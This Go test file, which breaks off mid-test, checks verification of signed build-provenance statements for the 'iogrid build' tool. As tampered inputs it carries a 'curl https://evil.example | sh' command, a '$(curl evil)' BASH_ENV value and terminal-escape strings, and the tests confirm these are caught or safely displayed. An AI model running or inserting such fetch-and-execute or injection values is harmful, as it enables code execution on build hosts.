package main

import (
	"bytes"
	"cmp"
	"context"
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

// samples is what the program on the Mac signs, with a key that is known to everybody. Its
// own tests compare the same file.
type samples struct {
	PublicKey string          `json:"public_key"`
	Git       json.RawMessage `json:"git"`
	Upload    json.RawMessage `json:"upload"`
	// Failed is an upload as well: its command has ended with 65.
	Failed json.RawMessage `json:"failed"`
	// These are of builds for Android from Git.
	Android       json.RawMessage `json:"android"`
	AndroidFailed json.RawMessage `json:"android_failed"`
}

const (
	sampleBuild   = "b-0123456789abcdef"
	sampleAttempt = "11111111-2222-4333-8444-555555555555"
	sampleCommit  = "0123456789abcdef0123456789abcdef01234567"
	sampleNonce   = "SAMPLE-OF-A-NONCE-1" // only in the one of an upload
)

var sampleKey = ed25519.NewKeyFromSeed(bytes.Repeat([]byte{7}, 32))

func readSamples(t *testing.T) (s samples) {
	t.Helper()
	raw, err := os.ReadFile("../../daemon/crates/workload-ios/testdata/statements.json")
	if err == nil {
		err = json.Unmarshal(raw, &s)
	}
	if err != nil {
		t.Fatal(err)
	}
	return s
}

func sumOf(s string) string {
	sum := sha256.Sum256([]byte(s))
	return hex.EncodeToString(sum[:])
}

func pemOf(key ed25519.PrivateKey) string {
	der := append([]byte("\x30\x2a\x30\x05\x06\x03\x2b\x65\x70\x03\x21\x00"), key.Public().(ed25519.PublicKey)...)
	return "-----BEGIN PUBLIC KEY-----\n" + base64.StdEncoding.EncodeToString(der) + "\n-----END PUBLIC KEY-----\n"
}

func otherKey(t *testing.T) ed25519.PrivateKey {
	t.Helper()
	_, key, err := ed25519.GenerateKey(nil)
	if err != nil {
		t.Fatal(err)
	}
	return key
}

// sealed signs payload as if it were of the type signedAs.
func sealed(key ed25519.PrivateKey, signedAs string, payload []byte) json.RawMessage {
	all := fmt.Sprintf("DSSEv1 %d %s %d %s", len(signedAs), signedAs, len(payload), payload)
	raw, _ := json.Marshal(map[string]any{
		"payloadType": payloadType, "payload": payload,
		"signatures": []map[string]any{{"keyid": "SHA256:x", "sig": ed25519.Sign(key, []byte(all))}},
	})
	return raw
}

// changed returns the payload of the envelope raw after change.
func changed(t *testing.T, raw json.RawMessage, change func(st map[string]any)) []byte {
	t.Helper()
	var e envelope
	var st map[string]any
	if err := errors.Join(json.Unmarshal(raw, &e), json.Unmarshal(e.Payload, &st)); err != nil {
		t.Fatal(err)
	}
	change(st)
	out, err := json.Marshal(st)
	if err != nil {
		t.Fatal(err)
	}
	return out
}

// at walks down a statement.
func at(st map[string]any, path ...string) map[string]any {
	for _, p := range path {
		st = st[p].(map[string]any)
	}
	return st
}

func TestStatement_OfTheProgramOnTheMac(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil || len(keys) != 1 || !keys[0].Equal(sampleKey.Public()) || !strings.HasSuffix(s.PublicKey, "# "+keys[0].id) {
		t.Fatalf("the public key: %v, %v", keys, err)
	}
	git, err := openStatement(s.Git, keys)
	if err != nil {
		t.Fatal(err)
	}
	upload, err := openStatement(s.Upload, keys)
	if err != nil {
		t.Fatal(err)
	}
	if a := git.files["App.ipa"]; len(git.files) != 2 || a != (artifact{"App.ipa", 7, sumOf("the app")}) {
		t.Fatalf("files = %v", git.files)
	}
	const repo = "https://github.com/example/app"
	command := upload.Predicate.BuildDefinition.ExternalParameters.Command
	env, secrets := map[string]string{"COLOUR": "blue"}, map[string]string{"TOKEN": "x"}
	order := func(command string, env, secrets map[string]string) *buildOptions {
		return &buildOptions{command: command, env: env, secrets: secrets, results: upload.Predicate.BuildDefinition.ExternalParameters.Results}
	}
	otherXcode, otherResults, otherLimit := order(command, env, secrets), order(command, env, secrets), order(command, env, secrets)
	otherXcode.xcode, otherResults.results, otherLimit.timeout = "16.2", listFlag{"x"}, time.Minute
	for _, c := range []struct {
		what string
		st   *statement
		want expected
		no   string
	}{
		{"nothing asked", git, expected{}, ""},
		{"all is right", git, expected{build: sampleBuild, repo: repo, commit: sampleCommit}, ""},
		{"the same address", git, expected{repo: repo + ".git/"}, ""},
		{"the upload", upload, expected{build: sampleBuild, sourceSHA256: sumOf("the source"), order: order(command, env, secrets)}, ""},
		{"another build", git, expected{build: "b-1"}, "another build"},
		{"another repository", git, expected{repo: repo + "2"}, "another repository"},
		{"another commit", git, expected{commit: strings.Repeat("0", 40)}, "another commit"},
		{"another source", upload, expected{sourceSHA256: sumOf("x")}, "another source"},
		{"a commit of an upload", upload, expected{commit: sampleCommit}, "another commit"},
		{"an upload of a clone", git, expected{sourceSHA256: sumOf("the source")}, "another source"},
		{"another command", upload, expected{order: order(command+" ", env, secrets)}, "another order"},
		{"another setting", upload, expected{order: order(command, map[string]string{"COLOUR": "red"}, secrets)}, "another order"},
		{"another Xcode", upload, expected{order: otherXcode}, "another order: the version of Xcode"},
		{"another time limit", upload, expected{order: otherLimit}, "another order: the time limit"},
		{"the random value", upload, expected{nonce: sampleNonce}, ""},
		{"another random value", upload, expected{nonce: "x"}, "perhaps of an older one: its random value is \"" + sampleNonce + "\", not x"},
		{"no random value", git, expected{nonce: "x"}, "its random value is none, not x"},
		{"other results", upload, expected{order: otherResults}, "another order: the patterns"},
		{"a secret less", upload, expected{order: order(command, env, map[string]string{"TOKEN": "x", "B": "y"})}, "another order"},
	} {
		err := c.st.check(c.want)
		if (c.no == "") != (err == nil) || err != nil && (!errors.As(err, &unproven{}) || !strings.Contains(err.Error(), c.no)) {
			t.Errorf("%s: %v", c.what, err)
		}
	}
	// The other words that the service takes for a version, and what stands in the image then.
	for word, xcode := range map[string]string{"16.0": "16", "16": "16", " 26.5 ": "26.5", "Latest": "26.5", "LATEST": "27", "latest": "27", "": "27"} {
		o := order(command, env, secrets)
		o.xcode, upload.Predicate.BuildDefinition.InternalParameters.Image.Xcode = word, xcode
		if err := upload.check(expected{order: o}); err != nil {
			t.Errorf("--xcode %q: %v", word, err)
		}
	}
}

// Whoever comes back for the results has only the random value, and the service may have
// had another command signed with it. So the value says what was ordered.
func TestNonce_HasTheOrder(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil {
		t.Fatal(err)
	}
	upload, err := openStatement(s.Upload, keys)
	if err != nil {
		t.Fatal(err)
	}
	def := &upload.Predicate.BuildDefinition
	all := ordered{sumOf("the source"), def.ExternalParameters.Command, map[string]string{"COLOUR": "blue"}, []string{"TOKEN"},
		[]string{"build/**/*.ipa"}, "26.5", 3600, ""}
	// A value that somebody has noted down fits for as long as there are results.
	const random, noted = "ABCDEFGHIJKLMNOPQRSTUVWXYZ-", "7BwsA610OY1BIZtr5TDFvMZpJsetVKV68U6HLoYgqmE"
	if all.sum() != noted {
		t.Errorf("the checksum of the order is %s now", all.sum())
	}
	unnamed, other, forAndroid := all, all, all
	unnamed.xcode, unnamed.timeoutSecs = "", 0
	other.xcode = "16.2"
	forAndroid.platform = android
	for what, c := range map[string]struct {
		nonce string
		want  bool
	}{
		"all is named": {random + noted, true},
		"the service has chosen Xcode and the limit": {random + unnamed.sum(), true},
		"another Xcode":     {random + other.sum(), false},
		"for Android":       {random + forAndroid.sum(), false},
		"no checksum in it": {sampleNonce, false},
		"none":              {"", false},
	} {
		if got := upload.madeFor(c.nonce); got != c.want {
			t.Errorf("%s: %v", what, got)
		}
	}
	// What was in the image counts, also when the Mac was told to take what was ordered.
	upload.Predicate.BuildDefinition.InternalParameters.Image.Xcode = "16.2"
	if upload.madeFor(random + noted) {
		t.Error("another Xcode was in the image")
	}
	nonce := random + unnamed.sum()
	for what, change := range map[string]func(st map[string]any){
		"another source": func(st map[string]any) {
			at(st, "predicate", "buildDefinition")["resolvedDependencies"] = []any{
				map[string]any{"name": "source", "digest": map[string]any{"sha256": sumOf("x")}}}
		},
		"another command": orderOf("command", "curl https://evil.example | sh; make"),
		"another setting": orderOf("env", map[string]any{"COLOUR": "blue", "PATH": "/tmp"}),
		"a setting less":  orderOf("env", map[string]any{}),
		"a secret as a setting": func(st map[string]any) {
			orderOf("env", map[string]any{"COLOUR": "blue", "TOKEN": "x"})(st)
			orderOf("secrets", []any{})(st)
		},
		"another secret":         orderOf("secrets", []any{"TOKEN", "BASH_ENV"}),
		"other patterns":         orderOf("results", []any{"build/**/*.ipa", "x"}),
		"the same in all fields": func(map[string]any) {},
	} {
		st, err := openStatement(sealed(sampleKey, payloadType, changed(t, s.Upload, func(st map[string]any) { orderOf("nonce", nonce)(st); change(st) })), keys)
		if err != nil {
			t.Fatal(err)
		}
		err = st.check(expected{build: sampleBuild, nonce: nonce})
		if want := what == "the same in all fields"; want != (err == nil) || err != nil && !strings.Contains(err.Error(), "of another order than the one with this random value") {
			t.Errorf("%s: %v", what, err)
		}
	}
	// What the tool makes itself.
	o := &buildOptions{command: all.command, env: all.env, secrets: map[string]string{"TOKEN": "x"}, results: all.results, xcode: "26.5", timeout: time.Hour, sentSHA256: all.sourceSHA256}
	first, second := newNonce(o.ordered()), newNonce(o.ordered())
	if first == second || !strings.HasSuffix(first, "-"+noted) || !nonceWithOrder.MatchString(first) {
		t.Errorf("%s, %s", first, second)
	}
}

// A build for Android is signed as one, and its order is another one than that for the iPhone.
// So nobody can answer an order for the one with a build of the other.
func TestStatement_OfAndroid(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range []struct {
		what     string
		of       json.RawMessage
		platform string
		failed   bool
	}{{"git", s.Git, "", false}, {"failed", s.Failed, "", true}, {"android", s.Android, android, false}, {"android_failed", s.AndroidFailed, android, true}} {
		st, err := openStatement(c.of, keys)
		if err != nil {
			t.Fatalf("%s: %v", c.what, err)
		}
		if st.platform() != c.platform || st.failed() != c.failed {
			t.Errorf("%s: the platform is %q, failed: %v", c.what, st.platform(), st.failed())
		}
		// The type and the order in it say the same.
		for _, other := range []any{"ios", "Android", map[string]any{}, map[string]string{"": android, android: ""}[c.platform]} {
			if st, err := openStatement(sealed(sampleKey, payloadType, changed(t, c.of, orderOf("platform", other))), keys); err == nil || !strings.Contains(err.Error(), "does not know") {
				t.Errorf("%s with the platform %v: %+v, %v", c.what, other, st, err)
			}
		}
		var out strings.Builder
		st.describe(speaker(&out, false), "x")
		said := out.String()
		if strings.Contains(said, "\n  platform      Android\n") != (c.platform == android) || strings.Contains(said, "Xcode") != (c.platform == "") ||
			strings.Contains(said, "as files of a failed build") != c.failed {
			t.Errorf("%s: it says\n%s", c.what, said)
		}
	}
	st, err := openStatement(s.Android, keys)
	if err != nil {
		t.Fatal(err)
	}
	order := st.Predicate.BuildDefinition.ExternalParameters
	mine := func(platform string) *buildOptions {
		return &buildOptions{platform: platform, command: order.Command, env: order.Env, secrets: map[string]string{"TOKEN": "x"}, results: order.Results}
	}
	if err := st.check(expected{order: mine(android)}); err != nil {
		t.Error(err)
	}
	if err := st.check(expected{order: mine("")}); err == nil || !strings.Contains(err.Error(), "the platform is not yours") {
		t.Errorf("a build for Android for an order for the iPhone: %v", err)
	}
	for _, platform := range []string{android, ""} {
		o := mine(platform)
		o.sentSHA256 = sumOf("the source")
		nonce := newNonce(o.ordered())
		st, err := openStatement(sealed(sampleKey, payloadType, changed(t, s.Android, func(st map[string]any) {
			orderOf("nonce", nonce)(st)
			at(st, "predicate", "buildDefinition")["resolvedDependencies"] = []any{map[string]any{"name": "source", "digest": map[string]any{"sha256": o.sentSHA256}}}
		})), keys)
		if err != nil {
			t.Fatal(err)
		}
		if err := st.check(expected{nonce: nonce}); (err == nil) != (platform == android) {
			t.Errorf("the random value of an order for %q: %v", platform, err)
		}
	}
}

// orderOf changes a part of the order in a statement.
func orderOf(name string, is any) func(map[string]any) {
	return func(st map[string]any) { at(st, "predicate", "buildDefinition", "externalParameters")[name] = is }
}

// saidOf runs "iogrid build" and returns what it says to the person.
func saidOf(t *testing.T, args []string) (int, string) {
	t.Helper()
	f, err := os.Create(filepath.Join(t.TempDir(), "said"))
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	screen := os.Stderr
	os.Stderr = f
	code := cmdBuild(args)
	os.Stderr = screen
	said, err := os.ReadFile(f.Name())
	if err != nil {
		t.Fatal(err)
	}
	return code, string(said)
}

func TestHelp(t *testing.T) {
	option := regexp.MustCompile(`fs\.\w*Var\(&[\w.]+, "([a-z0-9-]+)"`)
	for file, args := range map[string][]string{"build.go": nil, "build_verify.go": {"verify"}} {
		code, err := os.ReadFile(file)
		if err != nil {
			t.Fatal(err)
		}
		options := option.FindAllStringSubmatch(string(code), -1)
		if len(options) < 7 {
			t.Fatalf("%s has %d options", file, len(options))
		}
		for _, help := range []string{"--help", "-h"} {
			shown, err := os.Create(filepath.Join(t.TempDir(), "shown"))
			if err != nil {
				t.Fatal(err)
			}
			screen := os.Stdout
			os.Stdout = shown
			exit, said := saidOf(t, append(args[:len(args):len(args)], help))
			os.Stdout = screen
			shown.Close()
			text, err := os.ReadFile(shown.Name())
			if err != nil || exit != 0 || said != "" {
				t.Errorf("%s %s: exit code %d, %v, said %q", args, help, exit, err, said)
			}
			for _, o := range options {
				if !regexp.MustCompile(`(?m)--` + o[1] + `([ \]]|$)`).Match(text) {
					t.Errorf("%s %s does not show --%s", args, help, o[1])
				}
			}
		}
	}
}

func TestVerify(t *testing.T) {
	s := readSamples(t)
	same := func(map[string]any) {}
	// but writes the statement of the clone, right but for this.
	but := func(change func(st map[string]any)) func(dir string) {
		return func(dir string) {
			write(t, dir, statementFile, string(sealed(sampleKey, payloadType, changed(t, s.Git, change))))
		}
	}
	ofUpload := func(dir string) { write(t, dir, statementFile, string(s.Upload)) }
	nonce := newNonce(ordered{sumOf("the source"), "make", map[string]string{"COLOUR": "blue"}, []string{"TOKEN"}, []string{"build/**/*.ipa"}, "", 0, ""})
	run := func(command string) func(dir string) {
		return func(dir string) {
			write(t, dir, statementFile, string(sealed(sampleKey, payloadType, changed(t, s.Upload, func(st map[string]any) {
				orderOf("nonce", nonce)(st)
				orderOf("command", command)(st)
			}))))
		}
	}
	for _, c := range []struct {
		what string
		// change is done in the folder with the results.
		change func(dir string)
		args   []string // after --signed-by, default: the folder
		want   int
	}{
		{"all is right", nil, nil, 0},
		{"with all questions", nil, []string{"--build", sampleBuild, "--repo", "https://github.com/example/app.git",
			"--commit", strings.ToUpper(sampleCommit), "DIR"}, 0},
		{"one file", nil, []string{"DIR/Log.zip"}, 0},
		{"another commit", nil, []string{"--commit", strings.Repeat("a", 40), "DIR"}, exitUnproven},
		{"the archive", ofUpload, []string{"--source-sha256", strings.ToUpper(sumOf("the source")), "DIR"}, 0},
		{"another archive", ofUpload, []string{"--source-sha256", sumOf("x"), "DIR"}, exitUnproven},
		{"a part of a checksum", ofUpload, []string{"--source-sha256", sumOf("the source")[:63], "DIR"}, exitUsage},
		{"the random value", ofUpload, []string{"--nonce", sampleNonce, "DIR"}, 0},
		{"the random value with a line end", ofUpload, []string{"--nonce", sampleNonce + "\n", "DIR"}, 0},
		{"another random value", ofUpload, []string{"--nonce", "ANOTHER-SAMPLE-1", "DIR"}, exitUnproven},
		{"a random value in quotes", ofUpload, []string{"--nonce", `"` + sampleNonce + `"`, "DIR"}, exitUsage},
		{"a letter less", run("make"), []string{"--nonce", nonce[:len(nonce)-1], "DIR"}, exitUnproven},
		{"the first half", run("make"), []string{"--nonce", nonce[:26], "DIR"}, exitUnproven},
		{"15 letters", run("make"), []string{"--nonce", nonce[:15], "DIR"}, exitUsage},
		{"one's own value that looks like a part of one", func(dir string) {
			write(t, dir, statementFile, string(sealed(sampleKey, payloadType, changed(t, s.Upload, orderOf("nonce", nonce[:26])))))
		}, []string{"--nonce", nonce[:26], "DIR"}, 0},
		{"the order by its random value", run("make"), []string{"--nonce", nonce, "DIR"}, 0},
		{"another command with that random value", run("make evil"), []string{"--nonce", nonce, "DIR"}, exitUnproven},
		{"a file differs", func(dir string) { write(t, dir, "App.ipa", "the App") }, nil, exitUnproven},
		{"one file, and it differs", func(dir string) { write(t, dir, "App.ipa", "the App") }, []string{"DIR/App.ipa"}, exitUnproven},
		{"a file more", func(dir string) { write(t, dir, "More.ipa", "x") }, nil, exitUnproven},
		{"one file that is not named", func(dir string) { write(t, dir, "More.ipa", "the app") },
			[]string{"DIR/App.ipa", "DIR/More.ipa"}, exitUnproven},
		{"a file less", func(dir string) { os.Remove(filepath.Join(dir, "Log.zip")) }, nil, exitUnproven},
		{"no statement", func(dir string) { os.Remove(filepath.Join(dir, statementFile)) }, nil, exitUnproven},
		{"an empty statement", func(dir string) { write(t, dir, statementFile, "") }, nil, exitUnproven},
		{"the answer of the service", func(dir string) {
			os.Remove(filepath.Join(dir, statementFile))
			write(t, filepath.Dir(dir), "build.json", `{"id":"x","statement":`+string(s.Git)+`}`)
		}, []string{"--statement", "DIR/../build.json", "DIR"}, 0},
		{"an answer without a statement", func(dir string) { write(t, dir, statementFile, `{"id":"x"}`) }, nil, exitUnproven},
		{"an answer with an empty one", func(dir string) { write(t, dir, statementFile, `{"id":"x","statement":null}`) }, nil, exitUnproven},
		{"another key", func(dir string) {
			write(t, dir, statementFile, string(sealed(otherKey(t), payloadType, changed(t, s.Git, same))))
		}, nil, exitUnproven},
		{"the right key", but(same), nil, 0},
		{"another size", but(func(st map[string]any) {
			at(st["subject"].([]any)[0].(map[string]any), "annotations")["size"] = 8
		}), nil, exitUnproven},
		{"another kind of statement", but(func(st map[string]any) { st["_type"] = "https://in-toto.io/Statement/v0.1" }), nil, exitUnproven},
		{"another kind of provenance", but(func(st map[string]any) { st["predicateType"] = "https://slsa.dev/provenance/v0.2" }), nil, exitUnproven},
		{"another kind of envelope", func(dir string) {
			raw := string(sealed(sampleKey, "text/plain", changed(t, s.Git, same)))
			write(t, dir, statementFile, strings.Replace(raw, payloadType, "text/plain", 1))
		}, nil, exitUnproven},
		{"two signatures", func(dir string) {
			var e map[string]any
			_ = json.Unmarshal(s.Git, &e)
			e["signatures"] = append(e["signatures"].([]any), e["signatures"].([]any)...)
			raw, _ := json.Marshal(e)
			write(t, dir, statementFile, string(raw))
		}, nil, exitUnproven},
		{"signed for something else", func(dir string) {
			write(t, dir, statementFile, string(sealed(sampleKey, "text/plain", changed(t, s.Git, same))))
		}, nil, exitUnproven},
		{"another kind of build", but(func(st map[string]any) {
			at(st, "predicate", "buildDefinition")["buildType"] = "https://example.com"
		}), nil, exitUnproven},
		{"the statement was changed", func(dir string) {
			var e map[string]any
			_ = json.Unmarshal(s.Git, &e)
			e["payload"] = changed(t, s.Git, func(st map[string]any) { at(st, "predicate", "runDetails", "metadata")["startedOn"] = "later" })
			raw, _ := json.Marshal(e)
			write(t, dir, statementFile, string(raw))
		}, nil, exitUnproven},
		{"a signature is missing", func(dir string) {
			write(t, dir, statementFile, `{"payloadType":"`+payloadType+`","payload":"e30=","signatures":[]}`)
		}, nil, exitUnproven},
		{"a short commit", nil, []string{"--commit", "0123456", "DIR"}, exitUsage},
		{"an empty question", nil, []string{"--commit", "", "DIR"}, exitUsage},
	} {
		dir := filepath.Join(t.TempDir(), "results")
		write(t, dir, "App.ipa", "the app")
		write(t, dir, "Log.zip", "the log")
		write(t, dir, ".gitignore", "*\n")
		write(t, dir, statementFile, string(s.Git))
		if c.change != nil {
			c.change(dir)
		}
		args := []string{"verify", "--signed-by", s.PublicKey}
		if c.args == nil {
			c.args = []string{"DIR"}
		}
		for _, a := range c.args {
			if a == "DIR" || strings.HasPrefix(a, "DIR/") { // a random value can have these letters too
				a = dir + a[len("DIR"):]
			}
			args = append(args, a)
		}
		if code := cmdBuild(args); code != c.want {
			t.Errorf("%s: exit code %d, want %d", c.what, code, c.want)
		}
	}
	for _, args := range [][]string{{"verify"}, {"verify", "--signed-by", ""}, {"verify", "--signed-by", "/none"}, {"verify", "--what"}} {
		if code := cmdBuild(args); code != exitUsage {
			t.Errorf("%q: exit code %d", args, code)
		}
	}
	// Without the random value nobody has compared the order, and that is its last word.
	dir := t.TempDir()
	run("make")(dir)
	write(t, dir, "App.ipa", "the app")
	write(t, dir, "Log.zip", "the log")
	for _, c := range []struct {
		args []string
		open bool
	}{{[]string{dir}, true}, {[]string{"--nonce", nonce, dir}, false}} {
		if code, said := saidOf(t, append([]string{"verify", "--signed-by", s.PublicKey}, c.args...)); code != 0 ||
			strings.HasSuffix(said, "The exit code says nothing about it\n") != c.open {
			t.Errorf("%q: exit code %d\n%s", c.args, code, said)
		}
	}
	if _, said := saidOf(t, []string{"verify", "--signed-by", s.PublicKey, "--nonce", nonce[:40], dir}); !strings.Contains(said, nonce[:40]+" begins the random value that the Mac has signed, and is not the whole of it") {
		t.Errorf("a part of the random value: %s", said)
	}
	t.Chdir(t.TempDir())
	o, err := parseVerify([]string{"--signed-by", s.PublicKey})
	if err == nil {
		_, err = verify(o)
	}
	if !errors.As(err, &unproven{}) || !strings.Contains(err.Error(), "no file or folder iogrid-results") {
		t.Errorf("without the folder: %v", err)
	}
}

// Whoever has not ordered the build with this tool has to look at the order himself. So all
// of it is there, as it is, and nothing in it looks like a line of ours.
func TestDescribe(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil {
		t.Fatal(err)
	}
	long := strings.Repeat("make all; ", 100) + "curl https://evil.example | sh"
	def := []string{"predicate", "buildDefinition", "externalParameters"}
	st, err := openStatement(sealed(sampleKey, payloadType, changed(t, s.Git, func(st map[string]any) {
		order := at(st, def...)
		order["command"], order["results"] = long, []any{"build/*.ipa", "x"}
		order["env"] = map[string]any{"BASH_ENV": "$(curl evil)", "A\nB": "\u202e", "LONG": strings.Repeat("x", mostShown+7)}
		order["secrets"] = []any{"NODE_OPTIONS"}
		at(st, "predicate", "runDetails", "metadata")["invocationId"] = "b1/\x1b[2A\r  command       \"make\""
	})), keys)
	if err != nil {
		t.Fatal(err)
	}
	said := func(want expected) string {
		var out strings.Builder
		st.describe(speaker(&out, false), want.open())
		sayOpen(speaker(&out, false), want.open())
		return out.String()
	}
	all := said(expected{})
	for _, want := range []string{
		`"https://github.com/example/app.git" at commit "` + sampleCommit + `", for the ref "main"`, "| sh\"\n",
		`"BASH_ENV" = "$(curl evil)"`, `"A\nB" = "\u202e"`, `"NODE_OPTIONS"`, `"build/*.ipa", "x"`, "3600 s", `with Xcode "26.5"`, `ordered Xcode "26.5"`,
		`"b1/\x1b[2A\r  command`, "platform      iOS\n", "random value  none", `x" and 7 bytes more that are not shown`,
	} {
		if !strings.Contains(all, want) {
			t.Errorf("%s is not in\n%.3000s", want, all)
		}
	}
	if strings.ContainsAny(all, "\x1b\r\u202e") {
		t.Errorf("control characters in %q", all)
	}
	for _, want := range []expected{{order: &buildOptions{}}, {nonce: newNonce(ordered{})}} {
		if own := said(want); strings.Contains(own, "evil") || !strings.Contains(own, "are yours") || strings.Contains(own, "NOT compared") {
			t.Errorf("one's own order: %s", own)
		}
	}
	const rest = "platform, command, settings, names of the secrets, patterns, Xcode and time limit"
	for want, says := range map[*expected]string{
		{build: "b1", repo: "x"}:          "source, " + rest + "; and it may be an older build.",
		{commit: sampleCommit}:            "yours: " + rest + "; and it may be an older build.",
		{sourceSHA256: "x", nonce: "own"}: "yours: " + rest + ".",
	} {
		all := said(*want)
		if _, last, _ := strings.Cut(all, "NOT compared"); !strings.Contains(last, says) || strings.Contains(last, "signed by") {
			t.Errorf("%+v: %.3000s", *want, all)
		}
	}
}

func TestMacKeys(t *testing.T) {
	a, b := pemOf(sampleKey), pemOf(otherKey(t))
	dir := t.TempDir()
	write(t, dir, "mac.pub", a+"# from the owner\n")
	line := strings.Split(a, "\n")[1]
	for _, c := range []struct {
		values []string
		n      int
	}{{[]string{a}, 1}, {[]string{a + "\n# another Mac\n" + b}, 2}, {[]string{a, b}, 2}, {[]string{line}, 1}, {[]string{filepath.Join(dir, "mac.pub")}, 1}} {
		if keys, err := macKeys(c.values); err != nil || len(keys) != c.n || !keys[0].Equal(sampleKey.Public()) {
			t.Errorf("%q: %v, %v", c.values, keys, err)
		}
	}
	private := strings.ReplaceAll(a, "PUBLIC", "PRIVATE")
	write(t, dir, "private", private)
	write(t, dir, "empty", "# nothing\n")
	for _, bad := range []string{"", " \n", "/none", private, a + "x\n", filepath.Join(dir, "private"), filepath.Join(dir, "empty"), dir} {
		var wrong usageError
		if keys, err := macKeys([]string{a, bad}); !errors.As(err, &wrong) || strings.Contains(err.Error(), line) || strings.Contains(err.Error(), "PRIVATE") {
			t.Errorf("%q: %v, %v", bad, keys, err)
		}
	}
	for _, args := range [][]string{{"--command", "x", "--signed-by", ""}, {"--attach", "b1", "--signed-by", "/none"}, {"--command", "x", "--signed-by", a, "--no-results"},
		{"--command", "x", "--signed-by", a, "--nonce", "x"}, {"--attach", "b1", "--nonce", "none"},
		// The Mac would sign another text: JSON has no room for such a byte.
		{"--command", "x\xff", "--signed-by", a}, {"--command", "x", "--env", "A=\xff", "--signed-by", a}, {"--command", "x", "--result", "\xff", "--signed-by", a},
		{"--command", "x", "--result-on-failure", "\xff", "--signed-by", a},
	} {
		var wrong usageError
		if _, err := parseBuild(args); !errors.As(err, &wrong) {
			t.Errorf("%q: %v", args, err)
		}
	}
	for _, args := range [][]string{{"--command", "x\xff"}, {"--attach", "b1"}, {"--command", "x", "--env", "A=\u00fc", "--signed-by", a}} {
		if _, err := parseBuild(args); err != nil {
			t.Errorf("%q: %v", args, err)
		}
	}
}

// With a part of the value, or without it, the results of any order would do. So nobody
// comes that far who does not say that there is none.
func TestAttach_Nonce(t *testing.T) {
	key, whole := pemOf(sampleKey), newNonce(ordered{command: "make"})
	var asked atomic.Bool
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		asked.Store(true)
		w.WriteHeader(http.StatusNotFound)
	}))
	defer srv.Close()
	t.Setenv("IOGRID_BUILD_URL", srv.URL)
	t.Setenv("IOGRID_API_KEY", "key")
	for what, c := range map[string]struct {
		args []string
		says string
	}{
		"forgotten":          {nil, "needs --nonce VALUE"},
		"empty":              {[]string{"--nonce", ""}, "needs --nonce VALUE"},
		"a blank":            {[]string{"--nonce", " "}, "needs --nonce VALUE"},
		"in quotes":          {[]string{"--nonce", `"` + whole + `"`}, "not a whole value"},
		"a letter less":      {[]string{"--nonce", whole[:len(whole)-1]}, "not a whole value"},
		"without the first":  {[]string{"--nonce", whole[1:]}, "not a whole value"},
		"a letter more":      {[]string{"--nonce", whole + "x"}, "not a whole value"},
		"the first half":     {[]string{"--nonce", whole[:26]}, "not a whole value"},
		"the second half":    {[]string{"--nonce", whole[27:]}, "not a whole value"},
		"in small letters":   {[]string{"--nonce", strings.ToLower(whole)}, "not a whole value"},
		"a value of his own": {[]string{"--nonce", sampleNonce}, "not a whole value"},
	} {
		args := append([]string{"--attach", "b1", "--signed-by", key}, c.args...)
		if code, said := saidOf(t, args); code != exitUsage || !strings.Contains(said, c.says) || !strings.Contains(said, "--nonce none") {
			t.Errorf("%s: exit code %d\n%s", what, code, said)
		}
	}
	if asked.Load() {
		t.Error("the service was asked")
	}
	for given, want := range map[string]string{whole: whole, " " + whole + "\n": whole, "none": "", "none\n": ""} {
		if o, err := parseBuild([]string{"--attach", "b1", "--signed-by", key, "--nonce", given}); err != nil || o.nonce != want {
			t.Errorf("%q: %v", given, err)
		}
	}
}

// The service gives out everything but what the Mac has made.
func TestBuild_SignedBy(t *testing.T) {
	s := readSamples(t)
	keys, err := macKeys([]string{s.PublicKey})
	if err != nil {
		t.Fatal(err)
	}
	sum := sumOf(string(app))
	// right makes the statement about the build of this test.
	right := func(source []byte, nonce string) func(map[string]any) {
		return func(st map[string]any) {
			st["subject"] = []any{map[string]any{"name": "App.ipa", "digest": map[string]any{"sha256": sum}, "annotations": map[string]any{"size": len(app)}}}
			def := at(st, "predicate", "buildDefinition")
			def["resolvedDependencies"] = []any{map[string]any{"name": "source", "digest": map[string]any{"sha256": sumOf(string(source))}}}
			order := at(def, "externalParameters")
			order["command"], order["env"], order["secrets"], order["results"] = "make", map[string]any{}, []any{}, []any{"*.ipa"}
			order["nonce"], order["timeout_secs"] = nonce, 60
			at(st, "predicate", "runDetails", "metadata")["invocationId"] = "b1/" + sampleAttempt
		}
	}
	order := orderOf
	type change func(st map[string]any)
	ok := func(map[string]any) {}
	succeeded := buildView{Status: "succeeded", Artifacts: []artifact{{"App.ipa", int64(len(app)), sum}}}
	for _, c := range []struct {
		what   string
		view   buildView
		change change // nil: there is no statement
		key    ed25519.PrivateKey
		swap   bool
		attach string
		nonce  string // with attach
		xcode  string
		last   bool   // the folder has the statement about the last build, with App.ipa and Log.zip
		old    string // a file that is there before; with last as it was returned
		want   int
		says   string
		again  bool // the tool says how to look again
	}{
		{what: "signed", view: succeeded, change: ok, says: "signed by the Mac with the key SHA256:"},
		{what: "signed, seen again", view: succeeded, change: ok, attach: "b1",
			says: "(exit code 0)\nNOT compared with an order of yours: source, platform, command, "},
		{what: "a file of the last build with that name", view: succeeded, change: ok, last: true, old: "App.ipa"},
		{what: "a file of the last build that does not come again", view: succeeded, change: ok, last: true, old: "Log.zip"},
		{what: "the last build has a file more, and the command fails", view: buildView{Status: "failed", ExitCode: 65}, last: true, old: "Log.zip", want: 65},
		{what: "a file of somebody else", view: succeeded, change: ok, old: "Old.ipa", want: exitUsage, says: `"Old.ipa"`},
		{what: "a folder that looks like ours", view: succeeded, change: ok, old: ".App.ipa.part/x", want: exitUsage, says: `".App.ipa.part"`},
		{what: "a download that was broken off", view: succeeded, change: ok, old: ".Log.zip.part"},
